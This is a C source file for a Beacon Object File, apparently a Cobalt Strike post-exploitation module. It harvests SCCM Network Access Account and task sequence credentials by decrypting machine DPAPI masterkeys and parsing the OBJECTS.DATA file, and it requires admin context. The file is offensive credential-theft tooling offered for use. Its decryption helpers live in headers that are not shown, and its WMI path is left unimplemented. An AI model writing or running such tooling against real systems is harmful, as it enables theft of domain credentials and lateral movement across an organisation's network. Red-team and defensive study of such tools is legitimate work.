/*
 * sccm.c — BOF for SCCM credential triage
 *
 * Usage:
 *   sccm [/method:wmi|objectfile] [/target:PATH]
 *
 * Searches for SCCM Network Access Account (NAA) credentials
 * and task sequence credentials stored in DPAPI blobs.
 * Requires high integrity (admin).
 */
#include "beacon.h"
#include "bofdefs.h"
#include "dpapi_common.h"
#include "triage.h"
#include "helpers.h"

void go(char* args, int args_len) {
    datap parser;
    BeaconDataParse(&parser, args, args_len);

    char* method_str = BeaconDataExtract(&parser, NULL);
    char* target_str = BeaconDataExtract(&parser, NULL);

    if (!is_high_integrity()) {
        BeaconPrintf(CALLBACK_ERROR,
            "[!] SCCM triage requires high integrity (admin) context\n");
        return;
    }

    /* WMI retrieval (CCM_NetworkAccessAccount via root\ccm\policy) is not
     * implemented yet — only OBJECTS.DATA parsing is supported */
    if (method_str && _stricmp(method_str, "wmi") == 0) {
        BeaconPrintf(CALLBACK_ERROR,
            "[!] SCCM WMI method not yet implemented - use /method:objectfile\n");
        return;
    }

    wchar_t* target = NULL;
    if (target_str && strlen(target_str) > 0) target = utf8_to_wide(target_str);

    MASTERKEY_CACHE cache;
    mk_cache_init(&cache);

    /* Decrypt machine masterkeys first */
    triage_system_masterkeys(&cache);

    BeaconPrintf(CALLBACK_OUTPUT, "\n=== DPAPI SCCM (BOF) ===\n");

    triage_sccm(&cache, target);

    mk_cache_free(&cache);
    if (target) intFree(target);
}
